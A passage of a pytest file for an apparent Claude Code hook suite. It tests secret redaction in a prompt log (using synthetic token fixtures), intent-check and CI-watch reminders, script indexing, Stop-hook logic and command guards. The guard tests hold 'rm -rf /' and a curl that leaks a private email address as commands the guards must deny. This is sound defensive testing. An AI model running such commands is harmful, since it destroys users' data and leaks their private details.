        tmp_path, prompt="critique this song", CLAUDE_PID=claude_pid(True)
    )
    assert r.returncode == 0
    assert not _prompt_log_path(tmp_path).exists()
    run_prompt_log(tmp_path, prompt="critique this song", CLAUDE_PID=claude_pid(False))
    assert _prompt_log_path(tmp_path).exists()


def test_prompt_log_appends_second_line(tmp_path):
    run_prompt_log(tmp_path, prompt="first request")
    run_prompt_log(tmp_path, prompt="second request")
    lines = _prompt_log_path(tmp_path).read_text().splitlines()
    assert len(lines) == 2
    assert json.loads(lines[0])["prompt"] == "first request"
    assert json.loads(lines[1])["prompt"] == "second request"


def test_prompt_log_truncates_long_prompt(tmp_path):
    long_prompt = "x" * 2000
    r = run_prompt_log(tmp_path, prompt=long_prompt)
    assert r.returncode == 0
    entry = json.loads(_prompt_log_path(tmp_path).read_text().splitlines()[0])
    assert len(entry["prompt"]) == 500
    assert entry["len"] == 2000


def test_prompt_log_opt_out(tmp_path):
    r = run_prompt_log(
        tmp_path, prompt="should not be logged", DEV_HOOKS_PROMPT_LOG="false"
    )
    assert r.returncode == 0
    assert r.stdout == ""
    assert not _prompt_log_path(tmp_path).exists()


@pytest.mark.parametrize("stdin", ["not json", ""])
def test_prompt_log_exit0_on_malformed_input(tmp_path, stdin):
    r = run_prompt_log(tmp_path, payload=stdin)
    assert r.returncode == 0
    assert r.stdout == ""
    assert not _prompt_log_path(tmp_path).exists()


def test_prompt_log_silent_on_empty_prompt(tmp_path):
    r = run_prompt_log(tmp_path, payload={"prompt": "", "cwd": "/x/y"})
    assert r.returncode == 0
    assert r.stdout == ""
    assert not _prompt_log_path(tmp_path).exists()


def test_prompt_log_rotates_at_cap(tmp_path):
    log = _prompt_log_path(tmp_path)
    log.parent.mkdir(parents=True)
    log.write_text("old content that exceeds the tiny cap below\n")
    r = run_prompt_log(tmp_path, prompt="fresh", DEV_HOOKS_PROMPT_LOG_MAX_BYTES="20")
    assert r.returncode == 0
    rotated = log.parent / "prompts.jsonl.1"
    assert rotated.read_text().startswith("old content")
    lines = log.read_text().splitlines()
    assert len(lines) == 1
    assert json.loads(lines[0])["prompt"] == "fresh"


# ── prompt-log.sh: secret redaction ─────────────────────────────────────────────────
# Real credentials were pasted into prompts and persisted verbatim (2026-08-06, 2026-08-15,
# 2026-09-01 x2). The hook is the one place in the suite whose job is to write user text to
# disk, so the filter belongs here. Prefix rules are zero-false-positive; the assignment rule
# reuses the secret-name vocabulary from dangerous-command-guard.sh.

# Fixtures are SYNTHETIC: every value keeps a real token's prefix, charset and length but
# uses a sequential low-entropy filler, so nothing resembling a live credential is committed
# and gitleaks' entropy rules stay quiet. Two are still matched by gitleaks on prefix alone
# (Slack, PEM header) and carry an inline allow.
_FILL = "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"

REDACT_CASES = [
    ("ptr_" + _FILL + "ABCD=", "portainer"),
    ("ghp_" + _FILL, "github classic"),
    ("github_pat_11ABCDEFG0" + _FILL + "ABCD", "github fine-grained"),
    ("sk-ant-api03-" + _FILL + "-_", "anthropic"),
    ("sk-" + _FILL, "openai"),
    ("sk-proj-" + _FILL, "openai project"),
    ("xoxb-111111111111-2222222222222-" + _FILL, "slack bot"),  # gitleaks:allow
    ("AKIAIOSFODNN7EXAMPLE", "aws access key id"),
    ("glpat-" + _FILL, "gitlab pat"),
    ("bws_" + _FILL, "bitwarden secrets"),
    ("eyJ" + _FILL + "." + _FILL + "." + _FILL, "jwt"),
]


@pytest.mark.parametrize("secret,label", REDACT_CASES, ids=[c[1] for c in REDACT_CASES])
def test_prompt_log_redacts_secret_values(tmp_path, secret, label):
    run_prompt_log(tmp_path, prompt=f"here is the {label} token for you: {secret}")
    body = _prompt_log_path(tmp_path).read_text()
    assert secret not in body, f"{label} secret survived redaction"
    # Marker text varies by rule ([REDACTED], [REDACTED JWT], [REDACTED PRIVATE KEY]).
    assert "REDACTED" in body


def test_prompt_log_redacts_token_glued_to_previous_word(tmp_path):
    # Regression found by replaying the real log: the 2026-09-01 leak was typed with no space
    # ("...here api key to fix" + the token), so a leading \\b in the pattern missed it entirely.
    secret = "ptr_" + _FILL + "ABCD="
    run_prompt_log(
        tmp_path, prompt=f"credentials are invalid again, here api key to fix{secret}"
    )
    entry = json.loads(_prompt_log_path(tmp_path).read_text().splitlines()[0])
    assert secret not in entry["prompt"]
    assert entry["prompt"].endswith("to fixptr_[REDACTED]")


def test_prompt_log_redacts_secret_shaped_assignment(tmp_path):
    run_prompt_log(tmp_path, prompt=f"run PRETIX_API_TOKEN={_FILL} bin/rails x")
    entry = json.loads(_prompt_log_path(tmp_path).read_text().splitlines()[0])
    assert _FILL not in entry["prompt"]
    assert "PRETIX_API_TOKEN" in entry["prompt"]
    assert "[REDACTED]" in entry["prompt"]


def test_prompt_log_redacts_private_key_block(tmp_path):
    key = (
        "-----BEGIN OPENSSH PRIVATE KEY-----\n"  # gitleaks:allow
        + _FILL
        + "\n-----END OPENSSH PRIVATE KEY-----"
    )
    run_prompt_log(tmp_path, prompt=f"my key is\n{key}\nplease use it")
    body = _prompt_log_path(tmp_path).read_text()
    assert _FILL not in body
    assert "REDACTED" in body


# Values that merely look secret-ish must survive — the log stays useful for the weekly
# automation review only if ordinary text is untouched.
KEEP_CASES = [
    ("e47b9f4c8a1d2e3f4a5b6c7d8e9f0a1b2c3d4e5f", "40-char git sha"),
    ("/home/mick/Stack/Programmeren/dev-hooks/plugins", "absolute path"),
    ('PRETIX_API_TOKEN="$(cat ../../PRETIX_API_TOKEN)"', "command substitution"),
    ("I put the token in a file called PRETIX_API_TOKEN", "prose naming a token"),
    ("https://github.com/Screenly/Anthias/pull/3310", "url"),
    ("can you run the weekly review please", "ordinary prose"),
    ("the risk-assessment doc mentions asterisk-notes", "sk- inside a word"),
]


@pytest.mark.parametrize("text,label", KEEP_CASES, ids=[c[1] for c in KEEP_CASES])
def test_prompt_log_keeps_non_secrets(tmp_path, text, label):
    run_prompt_log(tmp_path, prompt=text)
    entry = json.loads(_prompt_log_path(tmp_path).read_text().splitlines()[0])
    assert entry["prompt"] == text, f"{label} was mangled by redaction"


def test_prompt_log_len_records_original_length(tmp_path):
    secret = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
    prompt = f"token: {secret}"
    run_prompt_log(tmp_path, prompt=prompt)
    entry = json.loads(_prompt_log_path(tmp_path).read_text().splitlines()[0])
    # len is the pre-redaction length, so prompt-size signals stay comparable across the log.
    assert entry["len"] == len(prompt)


def test_prompt_log_file_is_owner_only(tmp_path):
    run_prompt_log(tmp_path, prompt="anything")
    mode = _prompt_log_path(tmp_path).stat().st_mode & 0o777
    assert mode == 0o600, f"log is {mode:o}, expected 600"


# ── intent-check-reminder.sh (UserPromptSubmit) ──────────────────────────────────────
def _run_intent_check(prompt, env=None):
    return run_hook(
        "intent-check-reminder.sh",
        stdin=json.dumps({"prompt": prompt, "session_id": "ic"}),
        env=env,
    )


def test_intent_check_fires_on_thin_task():
    r = _run_intent_check("add dark mode to the settings page")
    assert r.returncode == 0
    payload = assert_json_with(r.stdout, "out of scope")
    assert payload["hookSpecificOutput"]["hookEventName"] == "UserPromptSubmit"


def test_intent_check_silent_in_a_nested_run(claude_pid):
    # A program wrote the prompt and reads the reply: nobody to play the brief back to.
    r = _run_intent_check(
        "add dark mode to the settings page", env=base_env(CLAUDE_PID=claude_pid(True))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_fires_on_polite_thin_task():
    # A leading politeness phrase is stripped before the verb check anchors.
    r = _run_intent_check("can you add a search box to the navbar")
    assert r.returncode == 0
    assert_json_with(r.stdout, "out of scope")


@pytest.mark.parametrize(
    "prompt",
    [
        "research gyms near the office with good showers",
        "can you find me a dentist near bethnal green",
        "draft an email to the landlord about the boiler",
        "look into CRMs for a small nonprofit",
    ],
)
def test_intent_check_fires_on_research_and_writing_asks(prompt):
    r = _run_intent_check(prompt)
    assert r.returncode == 0
    assert_json_with(r.stdout, "brief-back")


@pytest.mark.parametrize(
    "prompt", ["look at this error", "look up the capital of Uzbekistan"]
)
def test_intent_check_silent_on_look_at_and_look_up(prompt):
    r = _run_intent_check(prompt)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_when_why_present():
    r = _run_intent_check("add a logout button because users keep getting stuck")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_on_purpose_clause():
    # A "to <purpose>" clause is intent even without a "because"/"so that" marker.
    r = _run_intent_check("add a rate limiter to stop the API getting hammered")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_when_nongoal_present():
    r = _run_intent_check("refactor the auth module but don't touch the API")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_on_question():
    r = _run_intent_check("how does the parser work?")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_on_non_task_prompt():
    r = _run_intent_check("what should I name this variable")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_on_followup():
    r = _run_intent_check("now add the header too")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_on_too_short():
    r = _run_intent_check("fix it")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_silent_on_long_detailed_brief():
    r = _run_intent_check("add a feature " + "x" * 1200)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_intent_check_opt_out():
    r = _run_intent_check(
        "add dark mode to the settings page",
        env=base_env(DEV_HOOKS_INTENT_CHECK="false"),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@pytest.mark.parametrize("stdin", ["not json", ""])
def test_intent_check_exit0_on_malformed_input(stdin):
    r = run_hook("intent-check-reminder.sh", stdin=stdin)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── script-index.sh (SessionStart) ───────────────────────────────────────────────────
def _make_script(path, *, shebang="#!/usr/bin/env bash", desc=None, executable=True):
    body = shebang + "\n"
    if desc is not None:
        body += f"# short-description: {desc}\n"
    body += "echo hi\n"
    path.write_text(body)
    if executable:
        path.chmod(0o755)
    return path


def _bin_dir(tmp_path):
    d = tmp_path / "bin"
    d.mkdir()
    return d


def run_index(bin_dir, *, cwd=None, **env):
    return run_hook(
        "script-index.sh",
        stdin=json.dumps({"cwd": str(cwd or bin_dir)}),
        env=base_env(DEV_HOOKS_SCRIPT_DIR=str(bin_dir), **env),
    )


@requires_python3
def test_script_index_lists_described(tmp_path):
    b = _bin_dir(tmp_path)
    _make_script(b / "resize-imgs", desc="Resize images in a folder.")
    r = run_index(b)
    assert r.returncode == 0
    payload = json.loads(r.stdout)
    assert payload["hookSpecificOutput"]["hookEventName"] == "SessionStart"
    ctx = payload["hookSpecificOutput"]["additionalContext"]
    assert "resize-imgs — Resize images in a folder." in ctx
    # A script that ignores its arguments runs for real on `--help`, so the index must
    # say to check argument handling first, not "run --help" unconditionally.
    assert "ignores its arguments" in ctx


@requires_python3
def test_script_index_undescribed_placeholder(tmp_path):
    b = _bin_dir(tmp_path)
    _make_script(b / "dfv", desc=None)
    r = run_index(b)
    assert r.returncode == 0
    ctx = json.loads(r.stdout)["hookSpecificOutput"]["additionalContext"]
    assert "dfv" in ctx
    assert "short-description" in ctx  # the placeholder/ask-the-user note
    assert "read its source" in ctx  # not "run --help" on an unknown script


@requires_python3
def test_script_index_skips_non_shebang_and_non_executable(tmp_path):
    b = _bin_dir(tmp_path)
    (b / "notes.txt").write_text("just data, no shebang\n")
    (b / "notes.txt").chmod(0o755)
    _make_script(b / "noexec", desc="present but not executable", executable=False)
    r = run_index(b)
    # Neither qualifies → no shebang scripts → silent.
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@requires_python3
def test_script_index_opt_out(tmp_path):
    b = _bin_dir(tmp_path)
    _make_script(b / "resize-imgs", desc="x")
    r = run_index(b, DEV_HOOKS_SCRIPT_INDEX="false")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@requires_python3
def test_script_index_silent_empty_dir(tmp_path):
    r = run_index(_bin_dir(tmp_path))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_script_index_silent_missing_dir(tmp_path):
    r = run_hook(
        "script-index.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(DEV_HOOKS_SCRIPT_DIR=str(tmp_path / "nope")),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@requires_python3
def test_script_index_recurses_subdirectories(tmp_path):
    # A scripts repo organised into subdirs; the index should find scripts at depth.
    repo = tmp_path / "repo"
    (repo / "git").mkdir(parents=True)
    (repo / ".git").mkdir()  # hidden dir must be skipped
    _make_script(repo / "git" / "fetch-pr-diff", desc="Fetch a PR diff.")
    _make_script(repo / ".git" / "pre-commit", desc="hidden, skip me")
    r = run_index(repo)
    assert r.returncode == 0
    ctx = json.loads(r.stdout)["hookSpecificOutput"]["additionalContext"]
    assert "git/fetch-pr-diff — Fetch a PR diff." in ctx
    assert "pre-commit" not in ctx  # the .git script was skipped


@requires_python3
def test_script_index_scans_multiple_roots(tmp_path):
    bin_dir, repo = _bin_dir(tmp_path), tmp_path / "repo"
    repo.mkdir()
    _make_script(bin_dir / "dfv", desc="Docker info.")
    _make_script(repo / "resize", desc="Resize images.")
    r = run_hook(
        "script-index.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(DEV_HOOKS_SCRIPT_DIR=f"{bin_dir}:{repo}"),
    )
    assert r.returncode == 0
    ctx = json.loads(r.stdout)["hookSpecificOutput"]["additionalContext"]
    assert "dfv — Docker info." in ctx
    assert "resize — Resize images." in ctx


@requires_python3
def test_script_index_honors_ignore_globs(tmp_path):
    b = _bin_dir(tmp_path)
    _make_script(b / "mytool", desc="Real tool.")
    _make_script(b / "vocalinux", desc=None)  # app launcher, not a tool
    _make_script(b / "vocalinux-gui", desc=None)
    _make_script(b / "gext", desc=None)  # third-party install
    r = run_index(b, DEV_HOOKS_SCRIPT_IGNORE="*vocalinux*:gext")
    assert r.returncode == 0
    ctx = json.loads(r.stdout)["hookSpecificOutput"]["additionalContext"]
    assert "mytool — Real tool." in ctx
    assert "vocalinux" not in ctx  # neither vocalinux nor vocalinux-gui
    assert "gext" not in ctx


@requires_python3
def test_script_index_silent_when_all_ignored(tmp_path):
    b = _bin_dir(tmp_path)
    _make_script(b / "vocalinux", desc="x")
    r = run_index(b, DEV_HOOKS_SCRIPT_IGNORE="vocalinux")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── save-script-reminder.sh (Stop) ───────────────────────────────────────────────────
def _write_block(file_path, content):
    """A transcript line recording a Write tool_use of `content` to `file_path`."""
    return json.dumps(
        {
            "message": {
                "content": [
                    {
                        "type": "tool_use",
                        "name": "Write",
                        "input": {"file_path": str(file_path), "content": content},
                    }
                ]
            }
        }
    )


SHEBANG_PY = "#!/usr/bin/env python3\nprint(1)\n"


def run_save_script(tmp_path, *, transcript, cwd, **env):
    return run_hook(
        "save-script-reminder.sh",
        stdin=json.dumps({"transcript_path": str(transcript), "cwd": str(cwd)}),
        env=base_env(DEV_HOOKS_SCRIPT_DIR=str(tmp_path / "bin"), **env),
    )


@requires_python3
def test_save_script_fires_for_ephemeral(tmp_path):
    scratch, proj = tmp_path / "scratch", tmp_path / "proj"
    transcript = make_transcript(
        tmp_path / "t.jsonl",
        extra_lines=[_write_block(scratch / "one_off.py", SHEBANG_PY)],
    )
    r = run_save_script(tmp_path, transcript=transcript, cwd=proj)
    assert stop_blocked(r)
    ctx = json.loads(r.stdout)["reason"]
    assert "[save-script-reminder]" in ctx
    assert "one_off.py" in ctx


@requires_python3
def test_save_script_flags_in_repo_scripts_too(tmp_path):
    # A script written into the project repo IS flagged now (Claude decides whether to promote
    # it); only scripts already in a library root and non-scripts are excluded.
    proj, lib = tmp_path / "proj", tmp_path / "bin"
    transcript = make_transcript(
        tmp_path / "t.jsonl",
        extra_lines=[
            _write_block(proj / "in_repo_tool.py", SHEBANG_PY),  # in-repo -> flagged
            _write_block(lib / "saved_lib_tool", SHEBANG_PY),  # in library -> excluded
            _write_block(proj / "data.txt", "not a script\n"),  # no shebang -> excluded
        ],
    )
    r = run_save_script(tmp_path, transcript=transcript, cwd=proj)
    assert stop_blocked(r)
    ctx = json.loads(r.stdout)["reason"]
    assert "in_repo_tool.py" in ctx
    assert "saved_lib_tool" not in ctx


@requires_python3
def test_save_script_excludes_all_library_roots(tmp_path):
    # A script written into the SECOND (subdir of a) library root is already kept → silent.
    proj, bin_dir, repo = tmp_path / "proj", tmp_path / "bin", tmp_path / "repo"
    transcript = make_transcript(
        tmp_path / "t.jsonl",
        extra_lines=[_write_block(repo / "git" / "tool", SHEBANG_PY)],
    )
    r = run_hook(
        "save-script-reminder.sh",
        stdin=json.dumps({"transcript_path": str(transcript), "cwd": str(proj)}),
        env=base_env(DEV_HOOKS_SCRIPT_DIR=f"{bin_dir}:{repo}"),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@requires_python3
def test_save_script_silent_no_scripts(tmp_path):
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=2)
    r = run_save_script(tmp_path, transcript=transcript, cwd=tmp_path / "proj")
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@requires_python3
def test_save_script_opt_out(tmp_path):
    scratch = tmp_path / "scratch"
    transcript = make_transcript(
        tmp_path / "t.jsonl",
        extra_lines=[_write_block(scratch / "one_off.py", SHEBANG_PY)],
    )
    r = run_save_script(
        tmp_path,
        transcript=transcript,
        cwd=tmp_path / "proj",
        DEV_HOOKS_SAVE_SCRIPT="false",
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@requires_python3
def test_save_script_fire_once(tmp_path):
    scratch = tmp_path / "scratch"
    sentinel = "[save-script-reminder] scripts written this session not yet triaged for the library"
    transcript = make_transcript(
        tmp_path / "t.jsonl",
        extra_lines=[
            _write_block(scratch / "one_off.py", SHEBANG_PY),
            json.dumps({"message": {"content": sentinel}}),
        ],
    )
    r = run_save_script(tmp_path, transcript=transcript, cwd=tmp_path / "proj")
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_save_script_silent_without_transcript(tmp_path):
    r = run_hook(
        "save-script-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(DEV_HOOKS_SCRIPT_DIR=str(tmp_path / "bin")),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


# ── ci-watch-reminder.sh (PostToolUse Bash) ──────────────────────────────────────────
def _ci_repo(path, *, workflows=True):
    """A git repo, optionally with a GitHub Actions workflow (the run there is to watch)."""
    init_git_repo(path)
    if workflows:
        wf = path / ".github" / "workflows"
        wf.mkdir(parents=True)
        (wf / "ci.yml").write_text("name: ci\non: push\njobs:\n  x:\n    steps: []\n")
    return path


def _ci_watch(command, *, cwd, **env_overrides):
    env_overrides.setdefault("DEV_HOOKS_CI_WATCH", None)
    env_overrides.setdefault("DEV_HOOKS_CI_WATCH_SESSION", None)
    payload = {"tool_input": {"command": command}, "cwd": str(cwd), "session_id": "c1"}
    return run_hook(
        "ci-watch-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(**env_overrides),
    )


PUSH_COMMANDS = [
    "git push",
    "git push origin main",
    "git push --force-with-lease",
    "git -C sub push",
    "git commit -m x && git push",
    "GIT_PAGER=cat git push",
]


@pytest.mark.parametrize("command", PUSH_COMMANDS)
def test_ci_watch_fires_on_push_with_workflows(command, tmp_path):
    repo = _ci_repo(tmp_path)
    (repo / "sub").mkdir()  # `git -C sub push` runs in a real sub-directory of the repo
    r = _ci_watch(command, cwd=repo)
    assert r.returncode == 0
    assert_json_with(r.stdout, "watch")


# Not a `git push`: config with a pushurl, a switch, a subcommand that only starts "push",
# or text that merely mentions one (an echo, a commit message, a heredoc body).
NON_PUSH_COMMANDS = [
    "git config remote.origin.pushurl x",
    "git switch main",
    "git pushall",
    "git status",
    "echo 'git push'",
    "git commit -m 'then git push'",
    "python3 - <<'EOF'\nprint('git push')\nEOF",
    "cat <<EOF\nrun git push later\nEOF",
]


@pytest.mark.parametrize("command", NON_PUSH_COMMANDS)
def test_ci_watch_silent_on_non_push(command, tmp_path):
    repo = _ci_repo(tmp_path)
    r = _ci_watch(command, cwd=repo)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_ci_watch_silent_without_workflows(tmp_path):
    repo = _ci_repo(tmp_path, workflows=False)
    r = _ci_watch("git push", cwd=repo)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_ci_watch_silent_outside_git_repo(tmp_path):
    r = _ci_watch("git push", cwd=tmp_path)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_ci_watch_opt_out(tmp_path):
    repo = _ci_repo(tmp_path)
    r = _ci_watch("git push", cwd=repo, DEV_HOOKS_CI_WATCH="false")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# The dev-hooks mod watches the run itself and marks its session with its id.
def test_ci_watch_stands_down_when_the_mod_watches_this_session(tmp_path):
    repo = _ci_repo(tmp_path)
    r = _ci_watch("git push", cwd=repo, DEV_HOOKS_CI_WATCH_SESSION="c1")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# A nested claude inherits the marker but runs under its own session id, where no mod
# may be watching: it still nudges.
def test_ci_watch_nudges_when_the_marker_names_another_session(tmp_path):
    repo = _ci_repo(tmp_path)
    r = _ci_watch(
        "git push", cwd=repo, DEV_HOOKS_CI_WATCH_SESSION="some-parent-session"
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "watch")


# ── Stop decision: block, never halt ────────────────────────────────────────────────
def _with_stop_hook_active(payload):
    data = json.loads(payload)
    data["stop_hook_active"] = True
    return json.dumps(data)


def test_stop_hooks_block_rather_than_halt(tmp_path):
    # continue:false halts Claude; only decision:block makes it act in-turn
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    r = _run_review(tmp_path, _review_payload(tmp_path))
    assert r.returncode == 0
    out = json.loads(r.stdout)
    assert out == {"decision": "block", "reason": out["reason"]}
    assert out["reason"].startswith("[review-reminder]")


def test_voice_stop_blocks_rather_than_halts(tmp_path):
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / "post.md")])
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path)))
    assert r.returncode == 0
    out = json.loads(r.stdout)
    assert out == {"decision": "block", "reason": out["reason"]}


def test_stop_hooks_stand_down_once_a_stop_hook_is_active(tmp_path):
    # One forced continuation per natural stop; blocking again would chain
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    active = _with_stop_hook_active(_review_payload(tmp_path))
    assert stop_allowed(_run_review(tmp_path, active))
    assert stop_allowed(
        _run_cc(tmp_path, _with_stop_hook_active(_stop_payload(tmp_path)))
    )
    voice = tmp_path / "voice"
    voice.mkdir()
    _voice_repo(voice)
    vpayload = _voice_stop_payload(voice, [_voice_write_block(voice / "post.md")])
    vr = _run_voice_stop(
        _with_stop_hook_active(vpayload), base_env(TMPDIR=str(tmp_path))
    )
    assert stop_allowed(vr)


def _run_review_env(tmp_path, payload, **env):
    return run_hook(
        "review-reminder.sh",
        cwd=tmp_path,
        stdin=payload,
        env=base_env(TMPDIR=str(tmp_path), **env),
    )


def test_stop_hooks_stand_down_when_the_mod_runs_them(tmp_path):
    # The dev-hooks mod sets DEV_HOOKS_MOD_SESSION to its session id and runs the Stop
    # hooks itself; the copies Claude Code runs directly must then stay silent.
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    payload = _review_payload(tmp_path)
    session = json.loads(payload)["session_id"]
    r = _run_review_env(
        tmp_path, payload, DEV_HOOKS_MOD_SESSION=session, DEV_HOOKS_ORCHESTRATED=None
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_stop_hooks_run_when_the_mod_orchestrates_them(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    payload = _review_payload(tmp_path)
    session = json.loads(payload)["session_id"]
    r = _run_review_env(
        tmp_path, payload, DEV_HOOKS_MOD_SESSION=session, DEV_HOOKS_ORCHESTRATED="1"
    )
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[review-reminder]")


def test_stop_hooks_ignore_a_mod_marker_from_another_session(tmp_path):
    # A nested `claude` started from Bash inherits its parent's marker but has its own
    # session id; its Stop hooks must still run if its own mod isn't there to run them.
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    r = _run_review_env(
        tmp_path,
        _review_payload(tmp_path),
        DEV_HOOKS_MOD_SESSION="some-parent-session",
        DEV_HOOKS_ORCHESTRATED=None,
    )
    assert stop_blocked(r)


def _facts_file(tmp_path, skills=(), agents=()):
    path = tmp_path / "facts.json"
    path.write_text(
        json.dumps(
            {
                "updatedAt": 0,
                "skills": [{"skill": s, "at": 0} for s in skills],
                "agents": [
                    {"description": d, "subagentType": t, "at": 0} for d, t in agents
                ],
                "repos": [],
                "stops": [],
            }
        )
    )
    return str(path)


def test_review_reminder_counts_a_review_skill_run_inside_a_subagent(tmp_path):
    # The transcript only has the parent's tool calls; a subagent that ran /code-review
    # is visible in the mod's session facts alone.
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    r = _run_review_env(
        tmp_path,
        _review_payload(tmp_path),
        DEV_HOOKS_ORCHESTRATED="1",
        DEV_HOOKS_FACTS_FILE=_facts_file(tmp_path, skills=["code-review"]),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_review_reminder_counts_a_review_agent_from_the_facts(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    facts = _facts_file(
        tmp_path, agents=[("Review the session diff", "general-purpose")]
    )
    r = _run_review_env(
        tmp_path,
        _review_payload(tmp_path),
        DEV_HOOKS_ORCHESTRATED="1",
        DEV_HOOKS_FACTS_FILE=facts,
    )
    assert stop_allowed(r)


def test_review_reminder_still_fires_when_the_facts_show_no_review(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    facts = _facts_file(
        tmp_path,
        skills=["thinking-tools:self-rate"],
        agents=[("Fix the review findings", "general-purpose")],  # a doer, not a review
    )
    r = _run_review_env(
        tmp_path,
        _review_payload(tmp_path),
        DEV_HOOKS_ORCHESTRATED="1",
        DEV_HOOKS_FACTS_FILE=facts,
    )
    assert stop_blocked(r)


def test_review_reminder_ignores_an_unreadable_facts_file(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    bad = tmp_path / "facts.json"
    bad.write_text("{not json")
    r = _run_review_env(
        tmp_path,
        _review_payload(tmp_path),
        DEV_HOOKS_ORCHESTRATED="1",
        DEV_HOOKS_FACTS_FILE=str(bad),
    )
    assert stop_blocked(r)


def test_every_dev_hooks_stop_hook_goes_through_reminder_stop_init():
    # The stand-down lives in reminder_stop_init; a Stop hook that skipped it would run
    # twice once the mod orchestrates — once directly, once from the mod.
    hooks = json.loads((DEV_HOOKS / "hooks" / "hooks.json").read_text())
    commands = [h["command"] for g in hooks["hooks"]["Stop"] for h in g["hooks"]]
    assert commands
    for command in commands:
        script = HOOKS / command.split("/hooks/scripts/")[1].rstrip('"')
        assert "reminder_stop_init" in script.read_text(), script.name


def test_guard_smoke():
    # hk step guard-smoke: a crashing guard with onFailure: block refuses every call, its fix included
    def run(hook, tool, tool_input):
        payload = {"tool_name": tool, "tool_input": tool_input, "session_id": "smoke"}
        r = run_hook(hook, stdin=json.dumps(payload), env=base_env(DEV_HOOKS_PROBE="1"))
        assert r.returncode == 0, (hook, r.stderr)
        return r.stdout.strip()

    agent = "bot (me" + "@private-mail.net)"
    assert run("dangerous-command-guard.sh", "Bash", {"command": "ls -la"}) == ""
    assert '"deny"' in run(
        "dangerous-command-guard.sh", "Bash", {"command": "rm -rf /"}
    )
    assert (
        run(
            "private-email-guard.sh",
            "Write",
            {"file_path": "a.rb", "content": "@x = 1"},
        )
        == ""
    )
    assert '"deny"' in run(
        "private-email-guard.sh",
        "Bash",
        {"command": f"curl -A '{agent}' https://example.org"},
    )


def _broken_tool(tmp_path, name):
    """A PATH whose `name` exits 2, as a crashed or missing interpreter would."""
    bin_dir = tmp_path / "broken-bin"
    bin_dir.mkdir(exist_ok=True)
    stub = bin_dir / name
    stub.write_text("#!/bin/sh\nexit 2\n")
    stub.chmod(0o755)
    return f"{bin_dir}:{os.environ['PATH']}"


@pytest.mark.parametrize(
    "hook,tool,tool_input,broken",
    [
        (
            "private-email-guard.sh",
            "Bash",
            {"command": "curl -d 'from=me@private-mail.net' https://example.org"},
            "python3",
        ),
        ("dangerous-command-guard.sh", "Bash", {"command": "fnox get X"}, "awk"),
    ],
)
def test_guard_asks_when_its_check_cannot_run(tmp_path, hook, tool, tool_input, broken):
    payload = {"tool_name": tool, "tool_input": tool_input, "session_id": "e1"}
    env = base_env(PATH=_broken_tool(tmp_path, broken))
    env.setdefault("DEV_HOOKS_ALLOWED_EMAILS", ALLOWED)
    r = run_hook(hook, stdin=json.dumps(payload), env=env)
    assert r.returncode == 0, r.stderr
    out = json.loads(r.stdout)["hookSpecificOutput"]
    assert out["permissionDecision"] == "ask"
    assert out["permissionDecisionReason"].startswith(GUARD_PREFIX)
    assert "could not run" in out["permissionDecisionReason"]


def test_guard_fails_closed():
    # Claude Code 2.1.295+: a guard that can't start, times out or exits oddly blocks
    # the command instead of letting it through unchecked. Only the safety guards get this
    # (dcg-guard fails open like dcg itself); a reminder that crashes must never block work.
    hooks = json.loads((DEV_HOOKS / "hooks" / "hooks.json").read_text())["hooks"]
    guard = [
        h
